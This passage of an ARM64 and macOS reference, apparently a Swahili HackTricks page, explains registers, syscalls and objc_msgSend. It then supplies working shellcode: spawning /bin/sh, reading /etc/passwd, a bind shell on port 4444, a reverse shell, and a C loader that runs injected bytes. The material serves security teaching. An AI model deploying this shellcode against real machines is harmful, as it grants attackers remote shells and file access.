2. **Weka kiashiria kipya cha fremu**: `mov x29, sp` (huweka kiashiria kipya cha fremu kwa kazi ya sasa)
3. **Tenga nafasi kwenye steki kwa ajili ya vigeu vya ndani** (ikihitajika): `sub sp, sp, <size>` (ambapo `<size>` ni idadi ya baiti zinazohitajika)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Hitimisho la Kazi**

1. **Fungua nafasi ya vigeu vya ndani (ikiwa vilitengewa nafasi)**: `add sp, sp, <size>`
2. **Rejesha rejista ya kiungo na kiashiria cha fremu**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Rudi**: `ret` (hurudisha udhibiti kwa mwitaji kwa kutumia anwani iliyo kwenye rejista ya kiungo)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Ulinzi wa Kawaida wa Kumbukumbu wa ARM

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>Hali ya Utekelezaji ya AARCH32

Armv8-A inasaidia utekelezaji wa programu za biti 32. **AArch32** inaweza kutumia mojawapo ya **seti mbili za maagizo**: **`A32`** na **`T32`** , na inaweza kubadilisha kati yake kupitia **`interworking`**.\
Programu za **kiwango cha juu cha upendeleo** za biti 64 zinaweza kuratibu **utekelezaji wa programu za biti 32** kwa kufanya uhamisho wa kiwango cha ubaguzi hadi kiwango cha chini cha upendeleo cha biti 32.\
Kumbuka kuwa mpito kutoka biti 64 hadi biti 32 hutokea kwa kushusha kiwango cha ubaguzi (kwa mfano, programu ya biti 64 katika EL1 ikianzisha programu katika EL0). Hili hufanywa kwa kuweka **biti ya 4 ya** rejista maalumu **`SPSR_ELx`** **kuwa 1** wakati mnyororo wa mchakato wa `AArch32` uko tayari kutekelezwa, na sehemu iliyobaki ya `SPSR_ELx` huhifadhi CPSR ya programu za **`AArch32`** . Kisha, mchakato wenye upendeleo huita agizo la **`ERET`** ili kichakataji kihamie kwenye **`AArch32`** , kikiingia katika A32 au T32 kutegemea CPSR.

**`interworking`** hutokea kwa kutumia biti za J na T za CPSR. `J=0` na `T=0` humaanisha **`A32`** , na `J=0` na `T=1` humaanisha **T32**. Kimsingi, hii hutekelezwa kwa kuweka **biti ya chini kabisa kuwa 1** ili kuonyesha kwamba seti ya maagizo ni T32.\
Hii huwekwa wakati wa **maagizo ya tawi ya uingiliano,** lakini pia inaweza kuwekwa moja kwa moja kwa maagizo mengine wakati PC imewekwa kama rejista lengwa. Mfano:

Mfano mwingine:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Rejista

Kuna rejista 16 za biti 32 (r0-r15). **Kuanzia r0 hadi r14** zinaweza kutumika kwa **operesheni yoyote**, hata hivyo baadhi yake kwa kawaida hutengwa kwa matumizi maalum:

- **`r15`**: Kaunta ya programu (daima). Ina anwani ya maagizo yanayofuata. Katika A32, ya sasa + 8; katika T32, ya sasa + 4.
- **`r11`**: Kielekezi cha fremu
- **`r12`**: Rejista ya miito ya ndani ya utaratibu
- **`r13`**: Kielekezi cha staki (Kumbuka kwamba staki huwa imepangiliwa kwa baiti 16)
- **`r14`**: Rejista ya kiungo

Zaidi ya hayo, rejista huhifadhiwa nakala katika **`banked registries`**. Hizi ni sehemu zinazohifadhi thamani za rejista, na kuruhusu **kubadilisha muktadha kwa haraka** wakati wa kushughulikia vighairi na operesheni zenye upendeleo, ili kuepuka hitaji la kuhifadhi na kurejesha rejista mwenyewe kila mara.\
Hili hufanywa kwa **kuhifadhi hali ya kichakataji kutoka `CPSR` hadi `SPSR`** ya hali ya kichakataji ambako kimehamishiwa kwa sababu ya kighairi. Kighairi kinaporejea, **`CPSR`** hurejeshwa kutoka kwa **`SPSR`**.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Rejista ya Hali ya Programu ya Sasa

Katika AArch32, CPSR hufanya kazi kwa njia inayofanana na **`PSTATE`** katika AArch64, na pia huhifadhiwa katika **`SPSR_ELx`** kighairi kinapotokea ili utekelezaji uweze kurejeshwa baadaye:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Sehemu zimegawanywa katika makundi kadhaa:

- Rejista ya Hali ya Programu ya Programu-tumizi (APSR): Bendera za hesabu zinazoweza kufikiwa kutoka EL0
- Rejista za Hali ya Utekelezaji: Tabia ya mchakato (inasimamiwa na mfumo wa uendeshaji).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Rejista ya Hali ya Programu ya Programu-tumizi (APSR)

- Bendera za **`N`**, **`Z`**, **`C`**, **`V`** (kama zilivyo katika AArch64)
- Bendera ya **`Q`** : Huwa 1 kila **ujazaji kupita kiasi wa nambari kamili unapotokea** wakati wa utekelezaji wa agizo maalumu la hesabu linaloshughulikia ujazaji kupita kiasi. Ikishakuwa **`1`**, hubaki na thamani hiyo hadi iwekwe upya kuwa 0 kwa mkono. Zaidi ya hayo, hakuna agizo linalokagua thamani yake moja kwa moja; ni lazima isomwe kwa mkono.
- Bendera za **`GE`** (Kubwa kuliko au sawa na): Hutumika katika operesheni za SIMD (Agizo Moja, Data Nyingi), kama vile “jumlisha sambamba” na “toa sambamba”. Operesheni hizi huruhusu kuchakata vipengee vingi vya data kwa agizo moja.

  Kwa mfano, agizo la **`UADD8`** **hujumlisha jozi nne za baiti** (kutoka kwa operandi mbili za biti 32) sambamba na kuhifadhi matokeo katika rejista ya biti 32. Kisha **huweka bendera za `GE` katika `APSR`** kulingana na matokeo hayo. Kila alama ya GE inalingana na mojawapo ya nyongeza za baiti, ikionyesha ikiwa nyongeza ya jozi hiyo ya baiti **ilizidi kiwango**.

  Maelekezo ya **`SEL`** hutumia alama hizi za GE kutekeleza vitendo vya masharti.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Rejesta za Hali ya Utekelezaji

- Biti za **`J`** na **`T`** : **`J`** inapaswa kuwa 0, na ikiwa **`T`** ni 0, seti ya maelekezo ya A32 inatumika, na ikiwa ni 1, seti ya maelekezo ya T32 inatumika.
- **Rejesta ya Hali ya Kizuizi cha IT** (`ITSTATE`): Hizi ni biti za 10–15 na 25–26. Huhifadhi masharti ya maelekezo yaliyo ndani ya kikundi kilichoanzishwa na kiambishi awali cha **`IT`** .
- Biti ya **`E`** : Huonyesha **mpangilio wa baiti**.
- **Biti za Hali na Kinyago cha Vighairi** (0–4): Huamua hali ya sasa ya utekelezaji. Biti ya **5** huonyesha ikiwa programu inaendeshwa katika biti 32 (thamani 1) au biti 64 (thamani 0). Biti nyingine 4 huwakilisha **hali ya kighairi inayotumika kwa sasa** (kighairi kinapotokea na kushughulikiwa). Thamani iliyowekwa **huonyesha kipaumbele cha sasa** ikiwa kighairi kingine kitatokea wakati hiki kinashughulikiwa.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: Baadhi ya vighairi vinaweza kuzimwa kwa kutumia biti **`A`**, `I`, `F`. Ikiwa **`A`** ni 1, inamaanisha kuwa **aborti zisizolandanishwa** zitaanzishwa. **`I`** husanidiwa ili kujibu **maombi ya ukatizaji** kutoka kwenye maunzi ya nje (IRQ). Na F inahusiana na **maombi ya ukatizaji wa haraka** (FIR).

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>Miito ya mfumo ya BSD

Angalia [**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) au endesha `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h`. Miito ya mfumo ya BSD itakuwa na **x16 > 0**.

### <span class="translation-source-anchor" id="mach-traps"></span>Mitego ya Mach

Angalia `mach_trap_table` katika [**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html) na prototaipu katika [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h). Idadi ya juu zaidi ya mitego ya Mach ni `MACH_TRAP_TABLE_COUNT` = 128. Mitego ya Mach itakuwa na **x16 < 0**, kwa hiyo unahitaji kuita nambari kutoka kwenye orodha iliyotangulia kwa **alama ya kutoa**: **`_kernelrpc_mach_vm_allocate_trap`** ni **`-10`**.

Unaweza pia kuchunguza **`libsystem_kernel.dylib`** katika kitenganishi cha programu ili kupata jinsi ya kuita miito hii ya mfumo (na ya BSD):

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

Kumbuka kuwa **Ida** na **Ghidra** pia zinaweza kutenganisha **faili mahususi za dylib** kutoka kwenye kache kwa kupeana kache tu.

> [!TIP]
> Wakati mwingine ni rahisi zaidi kuchunguza msimbo **uliotenganishwa** kutoka kwenye **`libsystem_kernel.dylib`** **kuliko** kuchunguza **msimbo chanzo** , kwa sababu misimbo ya baadhi ya miito ya mfumo (BSD na Mach) hutengenezwa kupitia hati za programu (angalia maoni katika msimbo chanzo), ilhali katika dylib unaweza kuona kinachoitwa.

### <span class="translation-source-anchor" id="machdep-calls"></span>simu za machdep

XNU inasaidia aina nyingine ya simu zinazoitwa simu zinazotegemea mashine. Nambari za simu hizi hutegemea usanifu, na hakuna uhakika kwamba simu hizo au nambari zake zitabaki vilevile.

### <span class="translation-source-anchor" id="comm-page"></span>ukurasa wa comm

Huu ni ukurasa wa kumbukumbu unaomilikiwa na kernel ambao huwekwa kwenye nafasi ya anwani ya kila mchakato wa mtumiaji. Umekusudiwa kufanya mpito kutoka hali ya mtumiaji hadi nafasi ya kernel uwe wa haraka zaidi kuliko kutumia syscalls kwa huduma za kernel zinazotumiwa sana kiasi kwamba mpito huu usingekuwa na ufanisi.

Kwa mfano, simu ya `gettimeofdate` husoma thamani ya `timeval` moja kwa moja kutoka kwenye ukurasa wa comm.

### objc_msgSend

Kazi hii hupatikana mara nyingi katika programu bainari za Objective-C na Swift kwa sababu hutuma ujumbe kwa kitu cha Objective-C.

Vigezo ([maelezo zaidi katika hati](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)):<sup>[[4]](#references)</sup>

- x0: self -> Kielekezi cha instansi
- x1: op -> Kichaguaji cha mbinu
- x2... -> Hoja zilizobaki za mbinu iliyoombwa

Kwa hivyo, ukiweka breakpoint kabla ya tawi kuelekea kwenye kazi hii, unaweza kupata kwa urahisi kinachoombwa katika lldb kwa kutumia (katika mfano huu kitu kinaita kitu kutoka `NSConcreteTask` kitakachoendesha amri):

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0
<NSConcreteTask: 0x1052308e0>

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
<__NSArrayI 0x1736801e0>(
-c,
whoami
)
```

> [!TIP]
> Kwa kuweka kigezo cha mazingira **`NSObjCMessageLoggingEnabled=1`** , inawezekana kurekodi kwenye faili kama `/tmp/msgSends-pid` wakati kazi hii inapoitwa.
>
> Zaidi ya hayo, ukiweka **`OBJC_HELP=1`** na kuita programu bainari yoyote, unaweza kuona vigezo vingine vya mazingira unavyoweza kutumia **kurekodi** matukio ya vitendo fulani vya Objc-C.

Kazi hii inapoitiwa, ni lazima kupata mbinu inayoitwa ya instansi iliyobainishwa; kwa hili, utafutaji kadhaa hufanywa:

- Fanya utafutaji wa akiba wa matumaini:
  - Ikifaulu, maliza
- Pata runtimeLock (usomaji)
  - Ikiwa (realize && !cls->realized), realize class
  - Ikiwa (initialize && !cls->initialized), initialize class
- Jaribu akiba ya darasa lenyewe:
  - Ikifaulu, maliza
- Jaribu orodha ya mbinu za darasa:
  - Ikipatikana, jaza akiba na umalize
- Jaribu akiba ya darasa kuu:
  - Ikiwa imefaulu, maliza
- Jaribu orodha ya mbinu za superclass:
  - Ikiwa imepatikana, jaza akiba na umalize
- Ikiwa kuna (resolver), jaribu mbinu ya resolver, kisha urudie kuanzia utafutaji wa darasa
- Ikiwa bado uko hapa (= mengine yote yameshindwa), jaribu forwarder

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode

Kukompili:

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

Kutoa baiti:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

Kwa macOS mpya zaidi:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

<details>

<summary>Msimbo wa C wa kujaribu shellcode</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### Shell

Imetolewa [**hapa**](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s) na kuelezwa.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="with adr"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.

    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.

    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This is the address of "/bin/sh" string on the stack.
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.

    ; Make the syscall.

    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

```

{{#endtab}}

{{#tab name="with adr for linux"}}

```armasm
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Soma kwa kutumia cat

Mfano huu huita `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`. Rejista `x1` inaelekeza kwenye vekta ya hoja zinazotamatishwa kwa null, yenye viashiria vya mifuatano hiyo miwili.

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)

    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh-from-a-fork-so-the-main-process-is-not-killed"></span>Tekeleza amri kwa kutumia sh kutoka kwenye fork ili mchakato mkuu usiuawa

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the fork syscall
    mov x16, #2            ; Load the syscall number for fork (2) into x8
    svc 0                  ; Make the syscall
    cmp x1, #0             ; In macOS, if x1 == 0, it's parent process, https://opensource.apple.com/source/xnu/xnu-7195.81.3/libsyscall/custom/__fork.s.auto.html
    beq _loop              ; If not child process, loop

    ; Prepare the arguments for the execve syscall

    sub sp, sp, #64        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, sh_path
    str x0, [x1]           ; Store the address of "/bin/sh" as the first argument
    adr x0, sh_c_option    ; Get the address of "-c"
    str x0, [x1, #8]       ; Store the address of "-c" as the second argument
    adr x0, touch_command  ; Get the address of "touch /tmp/lalala"
    str x0, [x1, #16]      ; Store the address of "touch /tmp/lalala" as the third argument
    str xzr, [x1, #24]     ; Store NULL as the fourth argument (end of arguments)

    adr x0, sh_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


_exit:
    mov x16, #1            ; Load the syscall number for exit (1) into x8
    mov x0, #0             ; Set exit status code to 0
    svc 0                  ; Make the syscall

_loop: b _loop

sh_path: .asciz "/bin/sh"
.align 2
sh_c_option: .asciz "-c"
.align 2
touch_command: .asciz "touch /tmp/lalala"
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Shell ya kusikiliza

Shell ya kusikiliza kutoka [https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s) kwenye **port 4444**<sup>[[2]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_bind:
    /*
     * bind(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 0.0.0.0 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #104
    svc  #0x1337

call_listen:
    // listen(s, 2)
    mvn  x0, x3
    lsr  x1, x2, #3
    mov  x16, #106
    svc  #0x1337

call_accept:
    // c = accept(s, 0, 0)
    mvn  x0, x3
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #30
    svc  #0x1337

    mvn  x3, x0
    lsr  x2, x16, #4
    lsl  x2, x2, #2

call_dup:
    // dup(c, 2) -> dup(c, 1) -> dup(c, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell ya kurejesha muunganisho

Kutoka [https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s), shell ya kurejesha muunganisho kwenda **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_connect:
    /*
     * connect(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 127.0.0.1 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    movk x1, #0x007F, lsl #32
    movk x1, #0x0100, lsl #48
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #98
    svc  #0x1337

    lsr  x2, x2, #2

call_dup:
    // dup(s, 2) -> dup(s, 1) -> dup(s, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [daem0nc0re/macOS_ARM64_Shellcode - shell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)
- [2] [daem0nc0re/macOS_ARM64_Shellcode - bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)
- [3] [daem0nc0re/macOS_ARM64_Shellcode - reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)
- [4] [Msanidi Programu wa Apple - 712 Objc Msgsend](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)
- [5] [Arm - Mwongozo wa Marejeo wa Usanifu wa Arm kwa usanifu wa A-profile](https://developer.arm.com/documentation/ddi0487/latest)
- [6] [Usalama wa Mfumo wa Apple - Uadilifu wa mfumo wa uendeshaji](https://support.apple.com/guide/security/sec8b776536b/web)

{{#include ../../../banners/hacktricks-training.md}}
